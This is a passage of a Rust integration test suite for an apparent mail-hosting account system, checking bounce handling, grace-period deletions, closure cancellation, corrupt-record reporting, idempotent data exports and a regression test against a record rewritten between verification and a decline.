        !fix.dir.join("store/accounts/secretary").exists(),
        "a forged report stopped the deletion: {}",
        fix.journal()
    );
}

/// A permanent report on a notice that is not a lifecycle notice is recorded but
/// does not raise the deletion alert: a bounced receipt is not "no channel
/// reached the member".
#[test]
fn a_bounced_receipt_does_not_raise_the_deletion_alert() {
    let fix = Fix::new("bounce-receipt");
    approved_paid(&fix, "secretary", "cash");
    let to = "secretary@kyriakon.net";
    let id = "0123456789abcdefghjkmnpqrs";
    let path = fix.dir.join("store/accounts/secretary/notices.jsonl");
    let mut notices = std::fs::read_to_string(&path).unwrap_or_default();
    notices.push_str(&format!(
        "{{\"version\":1,\"id\":\"{id}\",\"at\":\"2026-10-01T09:00:00Z\",\
         \"type\":\"prepaid.receipt\",\"subject\":\"Receipt for your payment.\",\
         \"to\":\"{to}\"}}\n"
    ));
    std::fs::write(&path, notices).unwrap();
    fix.bounce("dsn-receipt", "5.1.1", to, id);

    assert!(fix.drain().status.success());
    assert!(
        fix.read("accounts/secretary/notices.jsonl")
            .contains("\"delivery\":{\"status\":\"5.1.1\""),
        "the report was not recorded"
    );
    assert!(
        !fix.journal().contains("notice-secretary"),
        "a bounced receipt raised the deletion alert: {}",
        fix.journal()
    );
}

/// `notice stop` is the operator's decision, and it refuses when the reports do
/// not show a permanent failure at every address a lifecycle notice went to.
#[test]
fn notice_stop_refuses_without_a_permanent_failure_at_every_address() {
    let fix = Fix::new("bounce-stop-refuses");
    approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));

    let out = fix.ctl(&["notice", "stop", "secretary"]);
    assert!(!out.status.success(), "the stop was latched with no report");
    assert!(
        body(&out).contains("have not all hard-bounced"),
        "{}",
        body(&out)
    );
    assert!(
        fix.account("secretary").get("notice_stopped").is_none(),
        "a refused stop latched anyway"
    );
}

/// A soft bounce and ordinary mail to the bounce address move nothing: the
/// sender's queue is still trying, and a message that is not a permanent-failure
/// DSN is not a report. The expired grace deletes the account as it would with
/// no bounce at all.
#[test]
fn a_soft_bounce_or_ordinary_mail_does_not_stop_the_grace() {
    let fix = Fix::new("bounce-soft");
    approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    let (to, id) = last_notice(&fix, "secretary");
    fix.bounce("dsn-soft", "4.4.1", &to, &id);
    std::fs::write(
        fix.dir.join("store/bounce/new/receipt"),
        "From: hello@kyriakon.net\nSubject: Your message\n\nStatus: 5.1.1\n",
    )
    .unwrap();

    // The report is read and dropped, and no notice line is marked.
    assert!(fix.drain().status.success());
    assert!(
        fix.names("bounce/new").is_empty(),
        "the spool was not drained"
    );
    assert!(
        !fix.read("accounts/secretary/notices.jsonl")
            .contains("\"delivery\""),
        "a soft bounce was recorded as a failure"
    );

    // The final notice's week, so the deadline pass that follows finds it
    // recorded rather than sending it and moving the clock out seven days.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(6));
    fix.write_account("secretary", &account);
    assert!(fix.drain().status.success());

    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    fix.write_account("secretary", &account);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "a soft bounce or ordinary mail stopped a clock it never touched"
    );
}

/// A resend whose mail cannot leave changes nothing: the grace stays expired
/// and the stop stays latched, so the next pass still refuses to delete. The
/// line it recorded is taken back, and the retry with a working path clears it.
#[test]
fn a_resend_that_cannot_leave_keeps_the_stop() {
    let fix = Fix::new("bounce-resend-fails");
    approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    let (to, id) = last_notice(&fix, "secretary");
    fix.bounce("dsn-fail", "5.1.1", &to, &id);
    assert!(fix.drain().status.success());
    let out = fix.ctl(&["notice", "stop", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    fix.write_account("secretary", &account);
    assert!(fix.drain().status.success());
    assert_eq!(
        fix.account("secretary")["notice_stopped"]["status"],
        json!("5.1.1")
    );

    let before = fix.read("accounts/secretary/notices.jsonl").lines().count();
    fix.enqueuer_fails();
    let out = fix.ctl(&["notice", "resend", "secretary"]);
    assert!(
        !out.status.success(),
        "a resend that could not leave reported success: {}",
        body(&out)
    );
    let account = fix.account("secretary");
    assert_eq!(
        account["grace_until"],
        json!(kyriakon_control_core::util::date_after_days(-1)),
        "the date moved before the mail left: {account}"
    );
    assert_eq!(
        account["notice_stopped"]["status"],
        json!("5.1.1"),
        "the stop cleared before the mail left: {account}"
    );
    assert_eq!(
        fix.read("accounts/secretary/notices.jsonl").lines().count(),
        before,
        "the failed send left its notice line behind"
    );

    // With the mail path back, the same command clears it.
    fix.enqueuer_works();
    let out = fix.ctl(&["notice", "resend", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.account("secretary").get("notice_stopped").is_none());
}

/// A group's lifecycle notice is recorded against its site owner, so a hard
/// bounce at that account's only address stops the group's clock too. The
/// expired grace leaves every mailbox in place, `notice resend --group` clears
/// the stop and moves the group's date, and the ordinary deletion then runs.
#[test]
fn a_hard_bounced_group_notice_stops_the_group_deletion() {
    let fix = Fix::new("group-bounce-stop");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[("secretary", "parish-secretary")],
        &["parish-secretary"],
        Some(UPLOAD_KEY),
    );
    assert!(fix.drain().status.success());
    let path = fix.dir.join("store/groups/parish.example/group.json");
    let mut group: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    group["payment"]["window"]["state"] = json!("closed");
    group["grace_until"] = json!(kyriakon_control_core::util::date_after_days(6));
    std::fs::write(&path, serde_json::to_vec_pretty(&group).unwrap()).unwrap();

    // The final week's notice, recorded against the site owner.
    assert!(fix.drain().status.success());
    let notices = fix.read("accounts/parish-secretary/notices.jsonl");
    let notice: Value = notices
        .lines()
        .filter_map(|line| serde_json::from_str(line).ok())
        .find(|notice: &Value| notice["type"] == json!("group.final"))
        .expect("a group final notice");
    let to = notice["to"].as_str().unwrap().to_string();
    let id = notice["id"].as_str().unwrap().to_string();
    fix.bounce("group-dsn", "5.1.1", &to, &id);
    assert!(fix.drain().status.success());
    let out = fix.ctl(&["notice", "stop", "parish-secretary"]);
    assert!(out.status.success(), "{}", body(&out));

    // The grace has run out. The bounce leaves the body in place.
    let mut group: Value =
        serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    group["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    std::fs::write(&path, serde_json::to_vec_pretty(&group).unwrap()).unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.dir.join("store/groups/parish.example").exists(),
        "a hard-bounced group notice deleted the whole body unseen"
    );
    assert!(
        fix.dir.join("store/accounts/parish-secretary").exists(),
        "the site owner was deleted with the group"
    );
    let owner = fix.account("parish-secretary");
    assert_eq!(
        owner["notice_stopped"]["status"],
        json!("5.1.1"),
        "the group's clock was not stopped: {owner}"
    );

    // The resend names the body and clears the stop on the site owner. A named
    // working address is persisted on the owner so the next group notice uses it.
    let out = fix.ctl(&[
        "notice",
        "resend",
        "parish-secretary",
        "--group",
        "parish.example",
        "--to",
        "working-group@example.org",
    ]);
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(
        fix.account("parish-secretary")["outside_address"],
        json!("working-group@example.org"),
        "the group resend did not persist the working channel"
    );
    let group: Value = serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    assert_eq!(
        group["grace_until"],
        json!(kyriakon_control_core::util::date_after_days(40)),
        "the group's clock was not restarted: {group}"
    );
    assert!(
        fix.account("parish-secretary")
            .get("notice_stopped")
            .is_none(),
        "the resend did not clear the group's stop"
    );

    // With the date expired again, the ordinary group deletion runs.
    let mut group: Value =
        serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    group["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    std::fs::write(&path, serde_json::to_vec_pretty(&group).unwrap()).unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/groups/parish.example").exists(),
        "the resend did not clear the stop for the group"
    );
}

/// Resuming a lapsed account does not hand back full access while its payment
/// window is still closed: it stays lapsed, no restore runs, and the next pass
/// leaves it lapsed rather than finding nothing left to do.
#[test]
fn resuming_a_lapsed_account_keeps_it_lapsed() {
    let fix = Fix::new("resume-lapsed");
    approved_paid(&fix, "secretary", "cash");
    let mut account = fix.account("secretary");
    account["payment"]["window"]["closes_at"] = json!("2020-01-01T00:00:00Z");
    std::fs::write(
        fix.dir.join("store/accounts/secretary/account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();
    assert!(fix.drain().status.success());
    assert_eq!(fix.account("secretary")["state"], json!("lapsed"));

    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    let out = fix.ctl(&["resume", "secretary"]);
    assert!(
        !out.status.success(),
        "a resume that restored nothing reported success: {}",
        body(&out)
    );
    assert!(
        body(&out).contains("stays lapsed"),
        "the console did not say what happened: {}",
        body(&out)
    );

    let account = fix.account("secretary");
    assert_eq!(
        account["state"],
        json!("lapsed"),
        "an unpaid account was resumed to active with its window closed: {account}"
    );
    assert!(account.get("suspension_reason").is_none(), "{account}");
    assert!(
        !fix.scripts_log()
            .contains("lapse-user.sh --restore secretary"),
        "access was restored to an account that has not paid: {}",
        fix.scripts_log()
    );

    // Neither sweep touches an active account with a closed window, which is
    // why the resume itself has to keep it lapsed; a pass keeps it there.
    assert!(fix.drain().status.success());
    assert_eq!(
        fix.account("secretary")["state"],
        json!("lapsed"),
        "a later pass left the account active with its window closed"
    );
}

/// The terms promise a closure can be cancelled from the account page until the
/// deletion runs. A close then cancel leaves the account active and the next
/// sweep does not delete it, the ordinary close still deletes, and a cancel
/// filed after the purge is refused with the account gone.
#[test]
fn a_closure_can_be_cancelled_until_the_purge_runs() {
    let fix = Fix::new("cancel-close");
    fix.page_account("secretary", json!({}));

    fix.file_close("secretary");
    assert!(fix.drain().status.success());
    assert_eq!(fix.account("secretary")["state"], json!("closing"));

    fix.file_page_action("cancel-close", "secretary", json!({}));
    assert!(fix.drain().status.success());
    let account = fix.account("secretary");
    assert_eq!(account["state"], json!("active"), "{account}");
    assert!(
        account.get("closing_until").is_none(),
        "the window stayed after the cancellation: {account}"
    );
    assert!(
        fix.journal().contains("the closure is cancelled"),
        "{}",
        fix.journal()
    );
    assert!(fix.drain().status.success());
    assert!(
        fix.dir.join("store/accounts/secretary").exists(),
        "the sweep deleted an account whose closure was cancelled"
    );

    // The ordinary close is unchanged: the date ends and the account goes.
    fix.file_close("secretary");
    assert!(fix.drain().status.success());
    fix.amend_account("secretary", |account| {
        account["closing_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    });
    assert!(fix.drain().status.success());
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "a plain close did not delete the account"
    );

    // A cancel filed before the purge but applied after it is refused with the
    // account gone, and the page action's file goes with the refusal.
    let id = fix.file_page_action("cancel-close", "secretary", json!({}));
    assert!(fix.dir.join(format!("store/intents/{id}.json")).exists());
    assert!(fix.drain().status.success());
    assert!(
        fix.journal().contains("already been deleted"),
        "{}",
        fix.journal()
    );
    assert!(
        !fix.dir.join(format!("store/intents/{id}.json")).exists(),
        "a page refusal left its intent file"
    );
}

/// A lapse cannot be escaped by closing and cancelling: the closure remembers
/// the state it came from, so the cancel restores the lapse and the deletion
/// clock keeps running (#892).
#[test]
fn cancelling_a_lapsed_accounts_closure_restores_the_lapse() {
    let fix = Fix::new("cancel-close-lapsed");
    approved_paid(&fix, "secretary", "cash");
    fix.amend_account("secretary", |account| {
        account["payment"]["window"]["closes_at"] = json!("2020-01-01T00:00:00Z");
    });
    assert!(fix.drain().status.success());
    assert_eq!(fix.account("secretary")["state"], json!("lapsed"));

    fix.file_close("secretary");
    assert!(fix.drain().status.success());
    let account = fix.account("secretary");
    assert_eq!(account["state"], json!("closing"), "{account}");
    assert_eq!(
        account["closing_prior_state"],
        json!("lapsed"),
        "the closure did not record the state it came from: {account}"
    );

    fix.file_page_action("cancel-close", "secretary", json!({}));
    assert!(fix.drain().status.success());
    let account = fix.account("secretary");
    assert_eq!(
        account["state"],
        json!("lapsed"),
        "the cancellation promoted a lapse to active: {account}"
    );
    assert!(
        account.get("closing_until").is_none(),
        "the closing window stayed: {account}"
    );

    // The next pass leaves it lapsed and the deletion clock is still its own.
    assert!(fix.drain().status.success());
    assert_eq!(fix.account("secretary")["state"], json!("lapsed"));
}

/// A group mailbox that closes leaves the group's list, so cancelling the
/// closure puts it back: the body's address keeps delivering to it.
#[test]
fn cancelling_a_group_mailboxs_closure_returns_it_to_the_group() {
    let fix = Fix::new("cancel-close-group");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[
            ("secretary", "parish-secretary"),
            ("office", "parish-office"),
        ],
        &["parish-secretary", "parish-office"],
        Some(UPLOAD_KEY),
    );
    assert!(fix.drain().status.success());

    // The site owner cannot close through the account path, so the non-owner
    // mailbox is the one whose closure exercises the group-list round trip.
    fix.file_close("parish-office");
    assert!(fix.drain().status.success());
    let group: Value = serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    assert_eq!(group["accounts"], json!(["parish-secretary"]), "{group}");

    fix.file_page_action("cancel-close", "parish-office", json!({}));
    assert!(fix.drain().status.success());
    let group: Value = serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    let mut accounts: Vec<String> = serde_json::from_value(group["accounts"].clone()).unwrap();
    accounts.sort();
    assert_eq!(
        accounts,
        vec!["parish-office", "parish-secretary"],
        "the cancelled mailbox did not return to the group: {group}"
    );
    assert_eq!(fix.account("parish-office")["state"], json!("active"));
}

/// A suspension inside a group completes the ladder: the final notice at
/// grace - 7 and the mailbox's own deletion at grace, while the paid, active
/// group and its other mailboxes stay. Setting the group's grace from one
/// mailbox's suspension would delete a group nobody suspended.
#[test]
fn a_suspended_group_mailbox_is_deleted_on_its_own_grace() {
    let fix = Fix::new("suspend-group-mailbox");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[
            ("secretary", "parish-secretary"),
            ("office", "parish-office"),
        ],
        &["parish-secretary", "parish-office"],
        Some(UPLOAD_KEY),
    );
    assert!(fix.drain().status.success());
    // A group somebody has paid for, on a date of its own.
    let path = fix.dir.join("store/groups/parish.example/group.json");
    let mut group: Value =
        serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    group["payment"]["paid_until"] = json!(kyriakon_control_core::util::date_after_days(300));
    std::fs::write(&path, serde_json::to_vec_pretty(&group).unwrap()).unwrap();

    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "parish-secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    // One mailbox's suspension is not the group's: its grace and its window are
    // untouched.
    let group: Value = serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    assert!(group.get("grace_until").is_none(), "{group}");
    assert_eq!(
        group["payment"]["window"]["state"],
        json!("open"),
        "{group}"
    );

    // The final week: the suspension's own notice, naming the reason.
    fix.amend_account("parish-secretary", |account| {
        account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(6));
    });
    assert!(fix.drain().status.success());
    let notices = fix.read("accounts/parish-secretary/notices.jsonl");
    assert_eq!(
        notices.matches("account.suspended.final").count(),
        1,
        "{notices}"
    );
    assert!(notices.contains(reason), "the reason again: {notices}");

    // The date: the mailbox goes with its routes and keys, and the group and its
    // other mailbox stay.
    fix.amend_account("parish-secretary", |account| {
        account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    });
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/parish-secretary").exists(),
        "the suspended mailbox survived its grace"
    );
    assert!(
        fix.dir.join("store/accounts/parish-office").exists(),
        "the other mailbox went with it"
    );
    assert_eq!(fix.account("parish-office")["state"], json!("active"));
    let virtuals = fix.table("virtuals");
    assert!(
        !virtuals.contains("parish-secretary"),
        "the deleted mailbox's addresses stayed: {virtuals}"
    );
    assert!(virtuals.contains("parish-office"), "{virtuals}");
    let group: Value = serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    assert_eq!(group["accounts"], json!(["parish-office"]), "{group}");
    assert_eq!(
        group["payment"]["window"]["state"],
        json!("open"),
        "the paid group lapsed: {group}"
    );
    assert!(group.get("grace_until").is_none(), "{group}");
}

/// A corrupt account record is reported and skipped, not read as an account
/// that has gone: the healthy account beside it still lapses on time, and the
/// failure is mailed once rather than every minute.
#[test]
fn a_corrupt_account_record_is_reported_without_stopping_another_sweep() {
    let fix = Fix::new("corrupt-account-sweep");
    approved_paid(&fix, "secretary", "cash");
    let mut account = fix.account("secretary");
    account["payment"]["window"]["closes_at"] = json!("2020-01-01T00:00:00Z");
    std::fs::write(
        fix.path("store/accounts/secretary/account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();

    // A second account whose record a later write damages. The sweep lists it,
    // so it reaches the broken file before it reaches the healthy window.
    fix.page_account("broken", json!({}));
    std::fs::write(
        fix.path("store/accounts/broken/account.json"),
        b"{\"version\": 1, \"username\": \"brok",
    )
    .unwrap();

    let out = fix.drain();
    assert!(
        out.status.success(),
        "one damaged record stopped the pass: {}",
        body(&out)
    );

    // The healthy account settles: the closed window lapsed it.
    let account = fix.account("secretary");
    assert_eq!(account["state"], json!("lapsed"), "{account}");
    assert_eq!(
        account["payment"]["window"]["state"],
        json!("closed"),
        "{account}"
    );
    assert!(
        fix.scripts_log().contains("lapse-user.sh secretary"),
        "{}",
        fix.scripts_log()
    );

    // The damaged record is named once, journalled and mailed once.
    let sent = fix.sent();
    assert!(
        sent.contains("accounts/broken/account.json does not parse"),
        "{sent}"
    );
    assert_eq!(
        sent.matches("accounts/broken/account.json does not parse")
            .count(),
        1,
        "{sent}"
    );
    assert!(
        fix.journal()
            .contains("accounts/broken/account.json does not parse"),
        "{}",
        fix.journal()
    );
}

/// `show` and `approve` name the corrupt application record and the parse
/// error, rather than reporting that there is no application for the name.
#[test]
fn a_corrupt_application_record_is_named_by_show_and_approve() {
    let fix = Fix::new("corrupt-application");
    fix.filed("alice", "cash", &[("rail", "cash")]);
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        b"{\"username\": \"alice\", \"status_to",
    )
    .unwrap();

    for args in [vec!["show", "alice"], vec!["approve", "alice", TOKEN]] {
        let out = fix.ctl(&args);
        let text = body(&out);
        assert!(!out.status.success(), "{}: {text}", args.join(" "));
        assert!(
            text.contains(&format!("applications/{TOKEN}.json does not parse")),
            "{}: {text}",
            args.join(" ")
        );
        assert!(
            !text.contains("no application for alice"),
            "{}: {text}",
            args.join(" ")
        );
    }
}

/// A corrupt application is reported and skipped; the declined application
/// beside it still purges on the same pass.
#[test]
fn a_corrupt_application_does_not_stop_another_applications_purge() {
    let fix = Fix::new("corrupt-application-purge");
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("decline", "secretary");
    assert!(fix.drain().status.success());

    // Past the ninety days and the link's week, as the calendar does.
    let mut app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    app["decided_at"] = json!("2026-09-01T00:00:00Z");
    fix.rewrite_record(&app);
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    // An unrelated record that sorts before it and does not parse.
    std::fs::write(
        fix.path("store/applications/000-broken.json"),
        b"{\"username\": \"nobody",
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !std::path::Path::new(&fix.path(&format!("store/applications/{TOKEN}.json"))).exists(),
        "the healthy decline was not purged"
    );
    assert!(
        fix.scripts_log().contains("delete-user.sh secretary"),
        "{}",
        fix.scripts_log()
    );
    assert!(
        fix.sent()
            .contains("applications/000-broken.json does not parse"),
        "{}",
        fix.sent()
    );
}

/// The application scan cannot tell a corrupt file's username, so it fails with
/// the file named rather than reporting that the requested name has none.
#[test]
fn a_corrupt_application_beside_the_requested_one_is_named_by_show() {
    let fix = Fix::new("corrupt-application-sibling");
    fix.filed("alice", "cash", &[("rail", "cash")]);
    std::fs::write(fix.path("store/applications/000-broken.json"), b"{not json").unwrap();

    let out = fix.ctl(&["show", "alice"]);
    assert!(!out.status.success(), "{}", body(&out));
    assert!(
        body(&out).contains("applications/000-broken.json does not parse"),
        "{}",
        body(&out)
    );
    assert!(
        !body(&out).contains("no application for alice"),
        "{}",
        body(&out)
    );
}

/// A declinee whose account record is damaged is reported and left for the next
/// pass; the healthy account whose closing window has ended is still deleted in
/// the same pass.
#[test]
fn a_damaged_declinee_does_not_stop_a_healthy_closing_deletion() {
    let fix = Fix::new("purge-declined-damaged");
    fix.page_account(
        "secretary",
        json!({
            "state": "closing",
            "closing_until": kyriakon_control_core::util::date_after_days(-1),
        }),
    );
    // A declined application past both windows, for a name whose account record
    // is damaged: the purge cannot tell whether releasing the name would take an
    // account with it.
    let record = fix.filed("broken", "cash", &[("rail", "cash")]);
    let mut app = record.clone();
    app["stage"] = json!("declined");
    app["decided_at"] = json!("2026-09-01T00:00:00Z");
    fix.rewrite_record(&app);
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    std::fs::create_dir_all(fix.dir.join("store/accounts/broken")).unwrap();
    std::fs::write(
        fix.dir.join("store/accounts/broken/account.json"),
        b"{\"version\": 1, \"username\": \"brok",
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    // The healthy closing account is gone.
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "the healthy closing account was not deleted"
    );
    assert!(
        fix.scripts_log().contains("delete-user.sh secretary"),
        "{}",
        fix.scripts_log()
    );
    // The damaged declinee is named once and its application is kept for the
    // pass after the record is fixed.
    assert!(
        std::path::Path::new(&fix.path(&format!("store/applications/{TOKEN}.json"))).exists(),
        "the damaged declinee's application was purged on a guess"
    );
    let sent = fix.sent();
    assert!(
        sent.contains("accounts/broken/account.json does not parse"),
        "{sent}"
    );
    assert!(
        fix.journal()
            .contains("accounts/broken/account.json does not parse"),
        "{}",
        fix.journal()
    );
}

/// A self-service export from the account page closes its own request line: the
/// bundle's path, the day it was delivered and what was done are on the same
/// line, and the operator's docket does not list the member's own ask as open or
/// overdue. A retry after a crash before the journal line finishes the same
/// line rather than appending a second request.
#[test]
fn a_page_export_records_and_closes_its_request_line() {
    let fix = Fix::new("data-export-request-closed");
    fix.member_tree("secretary");
    approved_paid(&fix, "secretary", "cash");
    let id = fix.file_page_action("export", "secretary", json!({}));
    let filed = fix.read(&format!("intents/{id}.json"));
    assert!(fix.drain().status.success());

    let record = fix.read("accounts/secretary/requests.jsonl");
    let lines: Vec<Value> = record
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    assert_eq!(lines.len(), 1, "{record}");
    let line = &lines[0];
    assert_eq!(line["id"], id.as_str());
    assert_eq!(line["kind"], "access");
    assert_eq!(line["done_at"], line["received"], "{line}");
    assert_eq!(
        line["done"], "delivered to the member's export directory",
        "{line}"
    );
    assert!(
        line["bundle"].as_str().unwrap().contains("export/"),
        "{line}"
    );
    let out = fix.ctl(&["request", "list"]);
    assert!(out.status.success(), "{}", body(&out));
    assert!(body(&out).contains("no open requests"), "{}", body(&out));

    // A pass that delivered and closed but crashed before its journal line:
    // the intent and its request line are already there, so the retry settles
    // from the line's recorded bundle and delivers nothing again.
    let journal = fix.journal();
    let kept: String = journal
        .lines()
        .filter(|line| !line.contains(&format!("\"intent\":\"{id}\"")))
        .map(|line| format!("{line}\n"))
        .collect();
    std::fs::write(fix.dir.join("store/journal.jsonl"), kept).unwrap();
    std::fs::write(
        fix.dir.join("store/intents").join(format!("{id}.json")),
        filed,
    )
    .unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.journal().contains("\"outcome\":\"failed\""),
        "{}",
        fix.journal()
    );
    let record = fix.read("accounts/secretary/requests.jsonl");
    let again: Vec<Value> = record
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    assert_eq!(again.len(), 1, "the retry appended a request: {record}");
    assert_eq!(again[0]["done_at"], line["done_at"], "{record}");
    let out = fix.ctl(&["request", "list"]);
    assert!(body(&out).contains("no open requests"), "{}", body(&out));
}

/// A replayed pass over a mailed export settles from the closed request line and
/// mails nothing again: when only the close was guarded, the retry sent the
/// member a second encrypted copy.
#[test]
fn two_runs_over_one_export_intent_mail_nothing_twice() {
    let fix = Fix::new("data-export-twice-mail");
    let record = fix.filed_with("secretary", "cash", &[("rail", "cash")], None, None);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());
    fix.mail_key("secretary", crate::export::EXPORT_TEST_KEY);

    let id = fix.file_page_action("export", "secretary", json!({}));
    let filed = fix.read(&format!("intents/{id}.json"));
    assert!(fix.drain().status.success());
    let after_first = fix.snapshot();
    let subject = "Subject: Your kyriakon.net data export is ready";
    assert_eq!(fix.sent().matches(subject).count(), 1, "{}", fix.sent());

    // The same intent again, as a crash before the delete leaves it: the pass
    // re-reads it and must settle from the line rather than mailing again.
    std::fs::write(
        fix.dir.join("store/intents").join(format!("{id}.json")),
        &filed,
    )
    .unwrap();
    assert!(fix.drain().status.success());
    assert_eq!(
        fix.sent().matches(subject).count(),
        1,
        "a replayed pass mailed a second copy: {}",
        fix.sent()
    );
    assert_eq!(
        after_first,
        fix.snapshot(),
        "the second run changed the store"
    );
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
}

/// A delivery that slips past the day the request was recorded closes on the
/// day it was delivered, so a late answer does not read as on time.
#[test]
fn a_delayed_export_closes_on_the_day_it_delivers() {
    let fix = Fix::new("data-export-delayed-close");
    fix.member_tree("secretary");
    approved_paid(&fix, "secretary", "cash");
    let id = fix.file_page_action("export", "secretary", json!({}));
    // The request was filed two days before this pass delivers it.
    let out = fix.ctl(&[
        "request",
        "record",
        "--username",
        "secretary",
        "--kind",
        "access",
        "--received",
        "2020-01-01",
        "--evidence",
        "the account page's password check",
        "--identity",
        "password",
        "--id",
        &id,
    ]);
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.drain().status.success());

    let record = fix.read("accounts/secretary/requests.jsonl");
    let line: Value = serde_json::from_str(record.lines().next().unwrap()).unwrap();
    assert_eq!(line["received"], "2020-01-01", "{line}");
    assert_eq!(
        line["done_at"],
        kyriakon_control_core::util::date_after_days(0),
        "{line}"
    );
    assert_ne!(line["done_at"], "2020-01-01", "{line}");
}

/// The second read is the one a decline acts on. A record rewritten between
/// `verify` and the transition must fail the transition's own signature check,
/// not erase the account the rewritten record names: `erase_half_made` treats
/// any record with that name as this application's own.
#[test]
fn a_record_rewritten_between_verification_and_a_decline_erases_nothing() {
    use kyriakon_control_core::account::sign;
    use kyriakon_control_core::config::DrainConfig;
    use kyriakon_control_core::intent::{DecisionIntent, Intent};
    use kyriakon_control_core::store::journal::Journal;
    use kyriakon_control_core::store::{ApplicationRef, Store};

    let fix = Fix::new("decline-rewrite-between");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());

    // The account the second read would name, and the journal line the decline
    // used to take as reason to erase whatever that name is.
    fix.write_account(
        "www",
        &json!({
            "version": 1, "username": "www", "state": "active",
            "decision": "approve", "decided_at": "2026-10-02T09:00:00Z",
            "rail": "no_charge", "no_charge": true,
            "created_at": "2026-10-02T09:00:00Z",
        }),
    );
    std::fs::write(
        fix.path("store/journal.jsonl"),
        format!(
            "{{\"version\":1,\"at\":\"2026-10-02T09:00:00Z\",\"intent\":\"01H\",\"kind\":\"approve\",\"release\":\"test\",\"application\":{{\"username\":\"secretary\",\"status_token\":\"{TOKEN}\"}},\"outcome\":\"applying\"}}\n"
        ),
    )
    .unwrap();

    let cfg = DrainConfig::load(std::path::Path::new(&fix.config())).unwrap();
    let store = Store::new_for_test(&cfg.store_root);
    let key = sign::read_key(std::path::Path::new(&cfg.approval_key)).unwrap();
    // Signed over the genuine record, which is the record `verify` reads.
    let sig = fix.sign_action("decline");
    let intent = |username: &str| DecisionIntent {
        id: ulid(),
        kind: "decline".to_string(),
        filed_at: "2026-10-02T09:00:00Z".to_string(),
        application: ApplicationRef::application(username, TOKEN),
        action: "decline".to_string(),
        sig: sig.clone(),
    };
    let runtime = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    runtime.block_on(async {
        let journal = Journal::load(&store).await.unwrap();
        assert!(
            kyriakon_control_drain::verify(
                &Intent::Decision(intent("secretary")),
                &cfg,
                &store,
                &key,
                "",
                &serde_json::Value::Null,
            )
            .await
            .unwrap()
            .is_none(),
            "the genuine decision did not verify"
        );
        // The handler serves the second read: the victim's name, no domain, no
        // decided_at, and an intent that names the same victim.
        fix.amend_application(TOKEN, |record| {
